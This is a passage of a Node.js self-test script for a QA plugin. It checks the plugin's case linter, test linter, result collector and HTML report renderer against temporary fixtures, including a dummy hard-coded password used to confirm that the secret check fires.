#!/usr/bin/env node
// Self-test of every script in this plugin. Pure Node (>= 18), no shell, no dependencies, cross-platform.
//
//   node test/selftest.mjs
//   VT_PLAYWRIGHT_FROM=<dir with node_modules/playwright> node test/selftest.mjs   (adds the E2E kit checks)
//
// Fixtures are built in os.tmpdir() at run time. Fixtures that must contain fixed waits or secrets are
// assembled from pieces so this file itself passes core/lint-tests.mjs.
// Prints `ok` / `FAIL` per check; exit 1 when any check fails.
import { spawnSync } from "node:child_process";
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, readdirSync, existsSync, rmSync, statSync } from "node:fs";
import { createRequire } from "node:module";
import { fileURLToPath, pathToFileURL } from "node:url";
import os from "node:os";
import http from "node:http";
import path from "node:path";
import { createHash } from "node:crypto";
import { deflateRawSync, deflateSync } from "node:zlib";

const PLUGIN = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const T = mkdtempSync(path.join(os.tmpdir(), "vt-selftest-"));
let pass = 0;
let fail = 0;

function check(name, cond, info = "") {
  if (cond) {
    pass++;
    console.log(`ok   ${name}`);
  } else {
    fail++;
    console.log(`FAIL ${name}${info ? `\n     ${String(info).slice(0, 600).replace(/\n/g, "\n     ")}` : ""}`);
  }
}
const section = (s) => console.log(`\n== ${s}`);
/** run a plugin script: node <PLUGIN>/<script> ...args */
function run(script, args = [], { cwd = T, input, env } = {}) {
  const r = spawnSync(process.execPath, [path.join(PLUGIN, script), ...args], {
    cwd,
    input,
    env: { ...process.env, ...env },
    encoding: "utf8",
    timeout: 120000,
  });
  return { code: r.status, out: r.stdout || "", err: r.stderr || "", all: `${r.stdout || ""}${r.stderr || ""}` };
}
const w = (rel, text) => {
  const f = path.join(T, rel);
  mkdirSync(path.dirname(f), { recursive: true });
  writeFileSync(f, text);
  return f;
};
const j = (rel, obj) => w(rel, JSON.stringify(obj));
const readJson = (f) => JSON.parse(readFileSync(f, "utf8"));
const table = (head, rows) => [`| ${head.join(" | ")} |`, `|${head.map(() => "---").join("|")}|`, ...rows.map((r) => `| ${r.join(" | ")} |`)].join("\n");
const CASE_HEAD = ["ID", "Layer", "Flow", "Steps", "Expected", "Source", "Data", "Writes"];
const casesMd = (rows, { approved = true, extra = "" } = {}) =>
  [
    "# Cases — demo",
    "- Flows: flows.md (commit abc)",
    "- Environment: local   ·   Writes data: Y",
    approved ? "- Approved by: Tester   ·   Date: 2026-11-03" : "- Approved by: <name>   ·   Date: <date>",
    "",
    table(CASE_HEAD, rows),
    extra,
    "",
  ].join("\n");

// ── lint-cases ────────────────────────────────────────────────────────────────
section("lint-cases");
{
  const good = w("lc/good.md", casesMd([["A-001", "e2e", "E1", "search", "3 rows", "SRS 1", "record R1 in state open", "N"]]));
  let r = run("core/lint-cases.mjs", [good]);
  check("clean cases.md exits 0", r.code === 0, r.all);
  r = run("core/lint-cases.mjs", [good, "--require-approval"]);
  check("--require-approval passes when approved", r.code === 0, r.all);

  const bad = w(
    "lc/bad.md",
    casesMd(
      [
        ["A-001", "e2e", "E1", "search", "ok", "SRS 1", "record R1", "N"],
        ["A-001", "web", "", "x", "3 rows", "", "record R1", "X"],
        ["B-001", "ut", "B1", "f(1)", "2", "assumption", "any", "N"],
        ["B-002", "ut", "B2", "f(2)", "3", "SRS 2", "", "N"],
      ],
      { approved: false }
    )
  );
  r = run("core/lint-cases.mjs", [bad]);
  check("errors → exit 1", r.code === 1, r.all);
  check("vague expected is an error", /ERROR case A-001: Expected "ok" is not checkable/.test(r.out), r.out);
  check("duplicate ID / bad layer / empty Flow / empty Source / Writes", ["duplicate ID", 'layer "web"', "Flow empty", "Source empty", "Writes must be Y or N"].every((s) => r.out.includes(s)), r.out);
  check("Data warnings (any, empty)", /warn {2}case B-001: Data "any" is vague/.test(r.out) && /warn {2}case B-002: Data "" is vague/.test(r.out), r.out);
  check("assumption source warned", /case B-001: assumption/.test(r.out), r.out);
  const unapproved = w("lc/unapproved.md", casesMd([["A-001", "e2e", "E1", "s", "3 rows", "SRS 1", "record R1", "N"]], { approved: false }));
  r = run("core/lint-cases.mjs", [unapproved, "--require-approval"]);
  check("--require-approval fails when not approved", r.code === 1 && /not approved/.test(r.out), r.all);
  // "pending" header looks filled but is no approval (next.mjs would move on to step 6); fragments before the title
  const okMd = casesMd([["A-001", "e2e", "E1", "s", "3 rows", "SRS 1", "record R1", "N"]], { approved: false });
  r = run("core/lint-cases.mjs", [w("lc/pending.md", okMd.replace(/- Approved by:.*/, "- Approved by: pending (Vuong)   ·   Date: pending")), "--no-next"]);
  check("lint: 'Approved by: pending' is an error (not an approval)", r.code === 1 && /is not an approval/.test(r.out), r.all);
  r = run("core/lint-cases.mjs", [w("lc/glued.md", `| x | N |${okMd}`), "--no-next"]);
  check("lint: text before the # title is an error (broken write)", r.code === 1 && /line 1 must be the "# Cases/.test(r.out), r.all);
  r = run("core/lint-cases.mjs", []);
  check("no args → exit 2", r.code === 2);

  // UI column checked against design-data (fixture repo lc/ui: frame AUTH-01-M with nodes AUTH-01-M, AUTH-01-M-AU-06)
  const node = (id, kind) => ({ id, kind, status: "official", parent: null, name: id, figma: null, box: { x: 0, y: 0, w: 10, h: 10 } });
  j("lc/ui/design/design-data.json", { schemaVersion: 1, project: "demo", generatedAt: "2026-12-02", components: [], screens: [{ code: "AUTH-01-M", name: "Login", scr: "SCR-AUTH-01", source: "build", sections: [], loops: [], size: { w: 390, h: 800 }, image: "AUTH-01-M.png", nodes: [node("AUTH-01-M", "screen"), node("AUTH-01-M-AU-06", "button")] }] });
  w("lc/ui/test.config.json", "{}");
  j("lc/ui/contracts.config.json", { paths: { designData: "design/design-data.json" } });
  const UI_HEAD = [...CASE_HEAD, "UI"];
  const uiMd = (name, rows) => w(name, ["# Cases — demo", "- Flows: flows.md (commit abc)", "- Environment: local   ·   Writes data: Y", "- Approved by: Tester   ·   Date: 2026-11-03", "", table(UI_HEAD, rows), ""].join("\n"));
  const row = (id, layer, ui) => [id, layer, "E1", "s", "3 rows", "SRS 1", "record R1", "N", ui];
  const lint = (name, rows) => run("core/lint-cases.mjs", [uiMd(`lc/ui/${name}`, rows), "--no-next"]);
  r = lint("clean.md", [row("TC-AUTH-01-M-01", "e2e", "AUTH-01-M-AU-06"), row("TC-API-ORD-CREATE-01", "api", ""), row("TC-PRICING-01", "ut", "")]);
  check("new IDs + UI column: clean", r.code === 0 && !/ERROR|IDs not in the/.test(r.out), r.all);
  r = lint("errs.md", [row("TC-AUTH-01-M-02", "e2e", "AUTH-01-M-ZZ-09"), row("TC-AUTH-09-M-01", "e2e", "AUTH-01-M"), row("TC-AUTH-01-M-03", "e2e", "—")]);
  check("UI ID not in design-data → error", /ERROR case TC-AUTH-01-M-02: UI "AUTH-01-M-ZZ-09" is not in design-data\.json/.test(r.out) && r.code === 1, r.all);
  check("frame anchor not in design-data → error", /case TC-AUTH-09-M-01: frame AUTH-09-M is not in design-data\.json \(if AUTH-09-M is a scope, not a frame, rename it\)/.test(r.out), r.all);
  check("frame case with empty UI → error", /case TC-AUTH-01-M-03: UI empty — name the frame or the nodes the case uses/.test(r.out), r.all);
  r = lint("old.md", [row("A-001", "e2e", ""), row("A-002", "e2e", ""), row("A-003", "e2e", ""), row("A-004", "e2e", ""), row("TC-AUTH-01-M-01", "e2e", "AUTH-01-M")]);
  check("old IDs → one warning for the file (3 examples), exit 0", (r.out.match(/IDs not in the TC-<anchor>-<NN> form/g) || []).length === 1 && /\(A-001, A-002, A-003, …\)/.test(r.out) && r.code === 0, r.all);
  // the shipped template (with its sample rows) lints clean against a design-data with frame AUTH-01-M
  const tplText = readFileSync(path.join(PLUGIN, "templates/cases.md"), "utf8");
  r = run("core/lint-cases.mjs", [w("lc/ui/tpl-cases.md", tplText), "--no-next"]);
  check("template cases.md: 0 lint errors against design-data with frame AUTH-01-M", !/ERROR/.test(r.out), r.all);
  check("template: UI explanation exempts the TC-<frame>-UI case", /except the `TC-<frame>-UI` case/.test(tplText), "");
  const bare = uiMd("lc/nodesign/cases.md", [row("TC-AUTH-01-M-01", "e2e", "")]);
  w("lc/nodesign/test.config.json", "{}");
  r = run("core/lint-cases.mjs", [bare, "--no-next"]);
  check("no design-data → one warning, no UI errors", /design-data\.json not found .* UI column not checked/.test(r.out) && !/ERROR/.test(r.out) && r.code === 0, r.all);
  const { parseCases } = await import(pathToFileURL(path.join(PLUGIN, "core/parsers.mjs")).href);
  const f = uiMd("lc/ui/cells.md", [row("TC-AUTH-01-M-01", "e2e", "`AUTH-01-M-AU-06`; AUTH-01-M")]);
  check("UI cell separators", parseCases(f).cases[0].ui.join("|") === "AUTH-01-M-AU-06|AUTH-01-M" && parseCases(uiMd("lc/ui/dash.md", [row("TC-X-01", "ut", "—")])).cases[0].ui.length === 0);
}

// ── lint-tests ────────────────────────────────────────────────────────────────
section("lint-tests");
{
  const WAIT = "waitFor" + "Timeout";
  const SLEEP = "Thread." + "sleep";
  const PW = ["pass", "word"].join("");
  w("lt/ok.test.js", `await page.${WAIT}(100);\nexpect(1).toBe(1);\n`);
  w("lt/wait.test.js", `await page.${WAIT}(500);\n`);
  w("lt/Wait.java", `${SLEEP}(1000);\n`);
  w("lt/exempt.test.js", `await page.${WAIT}(800); // lint-${"ok"}: animation has no event\n`);
  w("lt/secret.test.js", `const ${PW} = "hunter2222";\nconst p2 = process.env.E2E_PW;\n`);
  let r = run("core/lint-tests.mjs", [path.join(T, "lt/ok.test.js")]);
  check("wait <= 200 ms passes", r.code === 0, r.all);
  r = run("core/lint-tests.mjs", [path.join(T, "lt/wait.test.js")]);
  check("fixed wait 500 ms → error", r.code === 1 && /fixed wait 500 ms/.test(r.out), r.all);
  r = run("core/lint-tests.mjs", [path.join(T, "lt/Wait.java")]);
  check("Java sleep 1000 ms → error", r.code === 1 && /fixed wait 1000 ms/.test(r.out), r.all);
  r = run("core/lint-tests.mjs", [path.join(T, "lt/exempt.test.js")]);
  check("`lint-ok:` exempts the line", r.code === 0, r.all);
  r = run("core/lint-tests.mjs", [path.join(T, "lt/secret.test.js")]);
  check("hard-coded secret → error", r.code === 1 && /hard-coded secret/.test(r.out) && !/:2 /.test(r.out), r.all);
  const CATCH = ".cat" + "ch(() => {})";
  w("lt/e2e-a.mjs", `import { createRun } from "./kit/e2e-kit.mjs";
const run = await createRun({ out: "W/e2e", file: "e2e-a.mjs" });\nawait page.waitForURL(/x/, { timeout: 8000 })${CATCH};\nawait page.locator("#a").waitFor({ timeout: 100 })${CATCH};\n`);
  w("lt/e2e-b.mjs", `const run = await createRun({ out: "W/e2e-b/" });\nawait page.locator("#a").waitFor({ state: "visible", timeout: 5000 });\n`);
  r = run("core/lint-tests.mjs", [path.join(T, "lt/e2e-a.mjs")]);
  check("swallowed 8000 ms wait → error, 100 ms ok; createRun out not named after the file → error", r.code === 1 && /:3 +wait of 8000 ms with its failure swallowed/.test(r.out) && !/:4 /.test(r.out) && /createRun out "W\/e2e" — use a folder named e2e-a/.test(r.out), r.all);
  r = run("core/lint-tests.mjs", [path.join(T, "lt/e2e-b.mjs")]);
  check("asserted wait and out folder named after the file pass", r.code === 0, r.all);
  r = run("core/lint-tests.mjs", [path.join(T, "lt/wait.test.js"), "--max-wait", "1000"]);
  check("--max-wait raises the limit", r.code === 0, r.all);
  r = run("core/lint-tests.mjs", [path.join(PLUGIN, "kit"), path.join(PLUGIN, "hooks"), path.join(PLUGIN, "test")]);
  check("plugin kit/ hooks/ test/ pass lint-tests", r.code === 0, r.all);
}

// ── collect ───────────────────────────────────────────────────────────────────
section("collect");
let results; // used by render-html
{
  const cases = w(
    "W/cases.md",
    casesMd(
      [
        ["P-001", "ut", "B1", "f(1)", "2", "SRS 1", "none: pure function", "N"],
        ["F-001", "ut", "B2", "g()", "throws E1", "SRS 2", "none: pure function", "N"],
        ["K-001", "e2e", "E1", "search", "3 rows", "SRS 3", "record R1", "N"],
        ["K-002", "e2e", "E2", "save", 'toast "saved"', "SRS 4", "record R2", "Y"],
        ["X-001", "e2e", "E3", "x", "code E9", "assumption", "record R3", "N"],
        ["N-001", "ut", "B3", "h()", "4", "SRS 5", "none: pure function", "N"],
      ],
      { extra: `\n## Not covered\n\n${table(["Flow ref", "Reason"], [["E9", "no UI"]])}` }
    )
  );
  j("W/e2e-a/e2e-results.json", {
    tests: [
      { file: "e2e-a.mjs", name: "[K-001] search", ids: ["K-001"], status: "passed", shots: [], aborted: [{ method: "POST", url: "http://x/api/save" }], writes: [] },
      { file: "e2e-a.mjs", name: "[K-002] save", ids: ["K-002"], status: "passed", shots: [], writesDeclared: true, aborted: [], writes: [{ method: "POST", url: "http://x/api/save", status: 200 }] },
    ],
  });
  j("W/e2e-b/e2e-results.json", { tests: [{ file: "e2e-b.mjs", name: "[X-001] x", status: "blocked", error: "environment test not allowed for writes", shots: [] }] });
  j("W/e2e-results.json", []);
  j("jest/fe.json", { testResults: [{ name: path.join(T, "a.test.js"), assertionResults: [{ title: "[P-001] f", fullName: "[P-001] f", status: "passed", ancestorTitles: [] }] }] });
  w("jest/junk.json", "not json");
  j("jest/other.json", { hello: 1 });
  w("jest/readme.txt", "x");
  const junit = w(
    "junit/TEST-G.xml",
    `<?xml version="1.0"?><testsuite name="G"><testcase classname="GTest" name="[F-001] g throws" time="0.012"><failure message="expected E1">trace</failure></testcase><testcase classname="GTest" name="untagged" time="0.001"/></testsuite>`
  );
  w("W/run-notes-a.md", "note from a");
  w("W/run-notes-b.md", "note from b");
  const notes1 = w("notes1.md", "single note");
  const diff = w(
    "W/diff.md",
    table(
      ["Diff", "Area", "Spec says", "Source", "Code does", "file:line", "Cases", "Decision"],
      [
        ["D1", "g", "throws E1", "SRS 2", "throws E2", "g.js:3", "F-001", ""],
        ["D2", "f", "2", "SRS 1", "2", "f.js:1", "P-001", "keep"],
        ["D3", "h", "4", "SRS 5", "5", "h.js:1", "N-001", ""],
      ]
    )
  );
  const data = w(
    "W/data-created.md",
    table(
      ["Case", "When", "Environment", "Record (key)", "Action", "How to delete / revert", "Status"],
      [
        ["K-002", "10:00", "local", "E2E001", "create", "Screen > Delete", "left"],
        ["K-002", "10:01", "local", "E2E001-H", "history row", "none in UI", "needs-be"],
        ["K-002", "10:02", "local", "E2E000", "create", "Screen > Delete", "deleted"],
      ]
    )
  );
  const ist = j("cov/coverage-final.json", {
    [path.join(T, "src/a.js")]: {
      path: path.join(T, "src/a.js"),
      statementMap: { 0: { start: { line: 1 } }, 1: { start: { line: 2 } } },
      s: { 0: 1, 1: 0 },
      fnMap: {},
      f: { 0: 1 },
      branchMap: {},
      b: { 0: [1, 0] },
    },
  });
  const jac = w(
    "cov/jacoco.xml",
    `<?xml version="1.0"?><report name="be"><package name="com/a"><sourcefile name="A.java"><line nr="1" mi="0" ci="1"/><counter type="INSTRUCTION" missed="1" covered="3"/><counter type="LINE" missed="0" covered="2"/><counter type="METHOD" missed="1" covered="1"/></sourcefile></package></report>`
  );
  const out = path.join(T, "W/results.json");
  const r = run("core/collect.mjs", [
    "--cases", cases, "--out", out, "--root", T,
    "--junit", path.join(T, "junit"), "--stack", "java",
    "--jest-dir", path.join(T, "jest"),
    "--e2e-dir", path.join(T, "W"),
    "--notes-dir", path.join(T, "W"),
    "--diff", diff, "--data", data,
    "--coverage", ist, "--label", "fe",
    "--coverage", jac, "--label", "be",
  ]);
  check("collect exits 0", r.code === 0, r.all);
  results = existsSync(out) ? readJson(out) : { tests: [], cases: [], inputs: {} };
  const byId = (id) => results.tests.find((t) => t.ids.includes(id));
  check("--junit dir: failed tagged test + untagged test, stack label", byId("F-001")?.status === "failed" && byId("F-001")?.stack === "java" && results.tests.some((t) => t.name === "untagged"), JSON.stringify(results.tests));
  check("--jest-dir picks only Jest JSON (skips junk / non-Jest)", results.inputs.jest?.length === 1 && byId("P-001")?.status === "passed", JSON.stringify(results.inputs.jest));
  check("--e2e-dir picks W/e2e-results.json + W/e2e*/", results.inputs.e2e?.length === 3, JSON.stringify(results.inputs.e2e));
  check("e2e aborted / writes / blocked carried", byId("K-001")?.aborted.length === 1 && byId("K-002")?.writes.length === 1 && byId("X-001")?.status === "blocked");
  check("--notes-dir collects run-notes*.md", /note from a/.test(results.notes) && /note from b/.test(results.notes), results.notes);
  check("--diff parsed", results.diff?.length === 3 && results.diff[0].cases[0] === "F-001", JSON.stringify(results.diff));
  check("--data parsed", results.dataCreated?.length === 3 && results.dataCreated[1].status === "needs-be");
  const tot = results.coverage?.totals || [];
  check("--coverage istanbul (50% statements)", tot[0]?.format === "istanbul" && Math.round(tot[0].statements) === 50, JSON.stringify(tot));
  check("--coverage jacoco (75% instructions, lines 100%)", tot[1]?.format === "jacoco" && tot[1].statements === 75 && tot[1].lines === 100 && tot[1].branches === null, JSON.stringify(tot));
  check("not covered table parsed", results.notCovered?.[0]?.ref === "E9");
  const cs = (id) => results.cases.find((c) => c.id === id);
  check("results.json cases carry status (no tests array)", cs("F-001")?.status === "failed" && cs("P-001")?.status === "passed" && !("tests" in (cs("F-001") || {})), JSON.stringify(results.cases?.slice(0, 2)));

  const out2 = path.join(T, "W/results2.json");
  const e2eA = path.join(T, "W/e2e-a/e2e-results.json");
  const jestF = path.join(T, "jest/fe.json");
  const r2 = run("core/collect.mjs", ["--cases", cases, "--out", out2, "--e2e-json", e2eA, "--jest-json", jestF, "--notes", notes1]);
  const res2 = existsSync(out2) ? readJson(out2) : {};
  check("--e2e-json + --jest-json + --notes", r2.code === 0 && res2.tests?.length === 3 && res2.notes === "single note", r2.all);
  const r3 = run("core/collect.mjs", ["--cases", cases, "--out", out2, "--bogus"]);
  check("unknown argument → exit 2", r3.code === 2);
}

// ── report-parts ──────────────────────────────────────────────────────────────
section("report-parts");
{
  const { notRunReason, runVerdict, expectedActual } = await import(pathToFileURL(path.join(PLUGIN, "core/report-parts.mjs")).href);
  const c = (id, layer, status, tests = []) => ({ id, layer, status, tests });
  const t = (status) => ({ status });
  const ranUt = [c("A", "ut", "notrun"), c("B", "ut", "passed", [t("passed")])];
  check("NOT RUN: layer ran, case has no test", /đã chạy nhưng không có test mang tag A/.test(notRunReason(ranUt[0], ranUt)), notRunReason(ranUt[0], ranUt));
  const noUt = [c("A", "ut", "notrun"), c("B", "api", "passed", [t("passed")])];
  check("NOT RUN: layer has no result at all → names the flag", /chưa có kết quả nào/.test(notRunReason(noUt[0], noUt)) && /--jest-json/.test(notRunReason(noUt[0], noUt)), notRunReason(noUt[0], noUt));
  const noApi = [c("A", "api", "notrun")];
  check("NOT RUN: api layer names --api-json", /--api-json/.test(notRunReason(noApi[0], noApi)), notRunReason(noApi[0], noApi));
  const skipOnly = [c("A", "ut", "notrun", [t("skipped")])];
  check("NOT RUN: a skipped test does not count as the layer having run", /bị skip/.test(notRunReason(skipOnly[0], skipOnly)) && !/đã chạy nhưng/.test(notRunReason(skipOnly[0], skipOnly)), notRunReason(skipOnly[0], skipOnly));
  const ea1 = expectedActual("S1 › G433 — no access: expected 'SAB3004' to be '' // Object.is equality\n\nAssertionError: S1 › G433 — no access: expected 'SAB3004' to be ''");
  check("expected/actual: chai 'expected <actual> to be <expected>' (value after 'expected' is the actual one)", ea1.length === 1 && ea1[0].label === "S1 › G433 — no access" && ea1[0].expected === "''" && ea1[0].actual === "'SAB3004'", JSON.stringify(ea1));
  const ea2 = expectedActual("above avg 1: grid rows expected 1[A] got 0[] | below avg 1: grid rows expected 3[B,C] got 0[]");
  check("expected/actual: 'expected X got Y', several parts split on ' | '", ea2.length === 2 && ea2[0].label === "above avg 1: grid rows" && ea2[0].expected === "1[A]" && ea2[0].actual === "0[]" && ea2[1].expected === "3[B,C]", JSON.stringify(ea2));
  const ea3 = expectedActual("S4 D534; S1 G431: expected { role: 'HRM' } to deeply equal { role: 'PIC' }");
  check("expected/actual: '; ' inside a label does not split it", ea3.length === 1 && ea3[0].label === "S4 D534; S1 G431" && ea3[0].expected === "{ role: 'PIC' }" && ea3[0].actual === "{ role: 'HRM' }", JSON.stringify(ea3));
  const ea4 = expectedActual("above avg 310.38: values [1] exp 1 got 0, vm.dataFilter [x]");
  check("expected/actual: 'exp X got Y, <context>' keeps the context apart", ea4.length === 1 && ea4[0].expected === "1" && ea4[0].actual === "0" && ea4[0].note === "vm.dataFilter [x]", JSON.stringify(ea4));
  const ea5 = expectedActual("expect(received).toBe(expected)\n\nExpected: 5\nReceived: 4");
  check("expected/actual: Jest 'Expected:' / 'Received:' lines", ea5.length === 1 && ea5[0].expected === "5" && ea5[0].actual === "4", JSON.stringify(ea5));
  check("expected/actual: no pattern → empty (raw error shown)", expectedActual("page select still visible").length === 0 && expectedActual("").length === 0);
  check("verdict: no cases → incomplete", runVerdict([], []) === "incomplete");
  check("verdict: failed case → fail", runVerdict([c("A", "ut", "failed", [t("failed")])], [t("failed")]) === "fail");
  check("verdict: all passed → pass", runVerdict([c("A", "ut", "passed", [t("passed")])], [t("passed")]) === "pass");
  check("verdict: passed + not run → incomplete", runVerdict([c("A", "ut", "passed", [t("passed")]), c("B", "ut", "notrun")], [t("passed")]) === "incomplete");
}

// ── render-html ───────────────────────────────────────────────────────────────
section("render-html");
{
  const r = run("core/render-html.mjs", [path.join(T, "W/results.json"), "--out", path.join(T, "W/report")]);
  check("exit 1 when a case failed", r.code === 1, r.all);
  const f = existsSync(path.join(T, "W/report")) ? readdirSync(path.join(T, "W/report")).find((x) => x.endsWith(".html")) : null;
  const html = f ? readFileSync(path.join(T, "W/report", f), "utf8") : "";
  const row = (id) => (html.match(new RegExp(`<tr[^>]*><td><b>${id}</b>[\\s\\S]*?</tr>`)) || [""])[0];
  check("case PASS", row("P-001").includes("✓ PASS"), row("P-001"));
  check("case FAIL", row("F-001").includes("✗ FAIL"), row("F-001"));
  check("case BLOCKED", row("X-001").includes("■ BLOCKED"), row("X-001"));
  check("case NOT RUN", row("N-001").includes("○ NOT RUN"), row("N-001"));
  check("case table keeps its columns + Evidence; no case cards", /<th>ID<\/th><th>Layer<\/th><th>Flow<\/th><th>Expected<\/th><th>Source<\/th><th>Status<\/th><th>Tests<\/th><th>Evidence<\/th>/.test(html) && !/<article class="case/.test(html), html.slice(html.indexOf('id="cases"'), html.indexOf('id="cases"') + 500));
  const detail = (id) => (html.match(new RegExp(`<tr class="detail"[^>]*id="d-${id}"[^>]*>[\\s\\S]*?</td></tr>`)) || [""])[0];
  check("A: a case's tests sit in a detail row under it — open for FAIL, hidden for PASS", /^<tr class="detail" id="d-F-001">/.test(detail("F-001")) && /class="err"/.test(detail("F-001")) && /^<tr class="detail" hidden id="d-P-001">/.test(detail("P-001")), detail("F-001").slice(0, 300) + "\n" + detail("P-001").slice(0, 200));
  check("scroll-spy uses the same offset as a menu click (scroll-padding-top)", /const spy = \(\) =>[\s\S]{0,200}scrollPaddingTop/.test(html));
  check("menu underlines the section in view (scroll-spy)", /\.topbar nav a\.on\{/.test(html) && /const spy = \(\) =>/.test(html) && /addEventListener\("scroll", spy/.test(html));
  check("case filters and the table header stay on top while the case table scrolls", /\.filters\{position:sticky;top:var\(--tb\)/.test(html) && /table\.cases thead th\{position:sticky;top:calc\(var\(--tb\) \+ var\(--fb\)\)/.test(html) && /setProperty\("--tb"/.test(html));
  check("case table has fixed widths for the short columns", /<table class="cases"><colgroup><col class="w-id"><col class="w-layer"><col class="w-flow"><col class="w-exp"><col class="w-src"><col class="w-status"><col class="w-tests"><col class="w-ev"><\/colgroup>/.test(html));
  check("A: no separate per-file test table", !/<table class="tests">/.test(html) && !/<th>Error \(expected \/ actual\)<\/th>/.test(html));
  check("B: filter bar (status buttons, layer select, search box)", /<div class="filters">/.test(html) && /data-f="failed"/.test(html) && /data-f="notrun"/.test(html) && /<select[^>]*id="f-layer"/.test(html) && /<input[^>]*id="f-text"/.test(html));
  check("B: case rows carry status / layer for the filter", /<tr id="c-F-001" class="case-row" data-status="failed" data-layer="ut">/.test(html), row("F-001").slice(0, 200));
  check("NOT RUN table in Cần xử lý gives the layer reason", /<section id="attention">[\s\S]*href="#c-N-001"[\s\S]*Layer ut (đã chạy nhưng không có test mang tag N-001|chưa có kết quả nào)/.test(html));
  check("D: failed cases in Cần xử lý are a short table linking to the case row", /<table class="att">[\s\S]*?<a href="#c-F-001">/.test(html.slice(html.indexOf('id="attention"'), html.indexOf('id="cases"'))));
  check("diff reproduced", row("D1").includes("✗ reproduced"), row("D1"));
  check("diff not reproduced", row("D2").includes("✓ not reproduced"), row("D2"));
  check("diff unverified", row("D3").includes("○ unverified"), row("D3"));
  check("data created + needs-be counts", html.includes("1 left in UI, 1 need BE/DB") && html.includes("E2E001-H"));
  check("write guard aborted / writes shown", html.includes("write guard aborted 1") && html.includes("POST http://x/api/save → 200") && html.includes("1 blocked by guard"));
  check("assumption count", html.includes("1 expected = assumption"));
  check("summary rows labelled, chips apply the case filter", /<div class="stat-row"><div class="stat-label"><b>Cases /.test(html) && /<a href="#cases" data-filter="failed" class="chip failed">1 fail\b/.test(html) && /id="cases"/.test(html), html.slice(html.indexOf('class="stats"'), html.indexOf('class="stats"') + 900));
  check("report: nav with 4 anchors, verdict banner, meta folded", /<header class="topbar">[\s\S]*?<nav>(?=[\s\S]*href="#overview")(?=[\s\S]*href="#attention")(?=[\s\S]*href="#cases")(?=[\s\S]*href="#appendix")/.test(html) && /class="verdict verdict-fail"/.test(html) && /<details class="meta-box"><summary>[^<]*<\/summary>[\s\S]*?Scope/.test(html), html.slice(0, 1500));
  const appendix = html.slice(html.indexOf('id="appendix"'));
  check("report: not-covered / diff / data / coverage sit in the collapsed appendix", ["not-covered", "diff", "data"].every((id) => appendix.includes(`id="${id}"`)) && /<details[^>]*id="diff"/.test(appendix) && !/<details[^>]*\bopen\b/.test(appendix), appendix.slice(0, 800));
  check("Needs attention: failed tests grouped, blocked / not-run cases listed", /<div class="group-title failed" id="failed">/.test(html) && /id="blocked"/.test(html) && /id="notrun"/.test(html));

  check("summary counts", html.includes("1 pass") || html.includes(">3 pass<"));
  check("untagged warning", html.includes("1 test(s) have no [ID] tag"));
  check("run notes embedded", html.includes("note from b"));

  const ok = { ...results, tests: results.tests.filter((t) => t.status !== "failed") };
  const okFile = w("W2/results.json", JSON.stringify(ok));
  const r2 = run("core/render-html.mjs", [okFile, "--out", path.join(T, "W2/report"), "--name", "fe"]);
  check("exit 0 without failures, --name in file name", r2.code === 0 && /[\\/]fe\.html$/.test(r2.out.trim()), r2.all);
  const r3 = run("core/render-html.mjs", [okFile, "--out", path.join(T, "W2/report"), "--keep"]);
  check("report has a fixed name (index.html), --keep copies to history/", r3.code === 0 && existsSync(path.join(T, "W2/report/index.html")) && readdirSync(path.join(T, "W2/report/history")).some((f) => /^report-\d{8}-\d{6}\.html$/.test(f)), r3.all);
  const r4 = run("core/render-html.mjs", [okFile, "--out", path.join(T, "W2/report")]);
  check("re-render replaces index.html, no new files", r4.code === 0 && readdirSync(path.join(T, "W2/report")).sort().join() === "fe.html,history,index.html", readdirSync(path.join(T, "W2/report")).join());
  // evidence, escaping, untagged tests, empty run
  const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==", "base64");
  const shotPath = path.join(T, "ev/ok.png");
  mkdirSync(path.dirname(shotPath), { recursive: true });
  writeFileSync(shotPath, PNG);
  const mk = (cases, tests) => ({ meta: { scope: "ev", generatedAt: "2026-12-03T00:00:00Z" }, cases, notCovered: [], diff: [], tests, coverage: null, notes: "", inputs: {}, dataCreated: [], triage: [] });
  const cs = (id, layer = "e2e") => ({ id, layer, flow: "E1", expected: "x", source: "SRS 1" });
  const tt = (name, ids, extra = {}) => ({ file: "e.mjs", name, ids, status: "passed", duration: 10, error: null, stack: "playwright", shots: [], ...extra });
  const evFile = w("ev/results.json", JSON.stringify(mk([cs("A<1>"), cs("B-1"), cs("C-1"), cs("D-1", "ut")], [tt("[A<1>] with shot", ["A<1>"], { shots: [shotPath] }), tt("[B-1] no shot", ["B-1"]), tt("[C-1] missing shot", ["C-1"], { shots: [path.join(T, "ev/gone.png")] }), tt("loose test", [])])));
  run("core/render-html.mjs", [evFile, "--out", path.join(T, "ev/report")]);
  const ev = readFileSync(path.join(T, "ev/report/index.html"), "utf8");
  const evRow = (id) => (ev.match(new RegExp(`<tr id="c-${id}"[^>]*>[\\s\\S]*?</tr>`)) || [""])[0];
  check("A: Evidence column shows a thumbnail for a case with a shot", /class="thumb"/.test(evRow("A&lt;1&gt;")), evRow("A&lt;1&gt;"));
  check("evidence: shot embedded; case with a shot has no 'thiếu evidence'", /<img /.test(ev) && !/thiếu evidence/.test(evRow("A&lt;1&gt;")), evRow("A&lt;1&gt;"));
  check("evidence: e2e case without shot is labelled in the case table, not failed", /thiếu evidence/.test(evRow("B-1")) && /✓ PASS/.test(evRow("B-1")), evRow("B-1"));
  check("evidence: missing shot file is shown and still counts as no evidence", /missing screenshot/.test(ev) && /thiếu evidence/.test(evRow("C-1")), evRow("C-1"));
  check("ids are escaped in id= and href=", /id="c-A&lt;1&gt;"/.test(ev) && !/id="c-A<1>"/.test(ev) && !/href="#c-A<1>"/.test(ev));
  check("tests without a case are listed apart", /<h3>Test không gắn case<\/h3>[\s\S]*loose test/.test(ev));
  check("not-run ut case: its layer has no result → says so", /Layer ut chưa có kết quả nào/.test(ev), ev.slice(ev.indexOf('id="attention"'), ev.indexOf('id="attention"') + 600));
  const dupFile = w("ev/dup.json", JSON.stringify(mk([cs("B")], [tt("[B] x [B]", ["B", "B"], { file: "b.spec.ts", stack: "playwright", status: "failed", error: "boom", exchanges: [{ method: "GET", url: "http://x/a", status: 500, ms: 3 }] })])));
  run("core/render-html.mjs", [dupFile, "--out", path.join(T, "ev/report3")]);
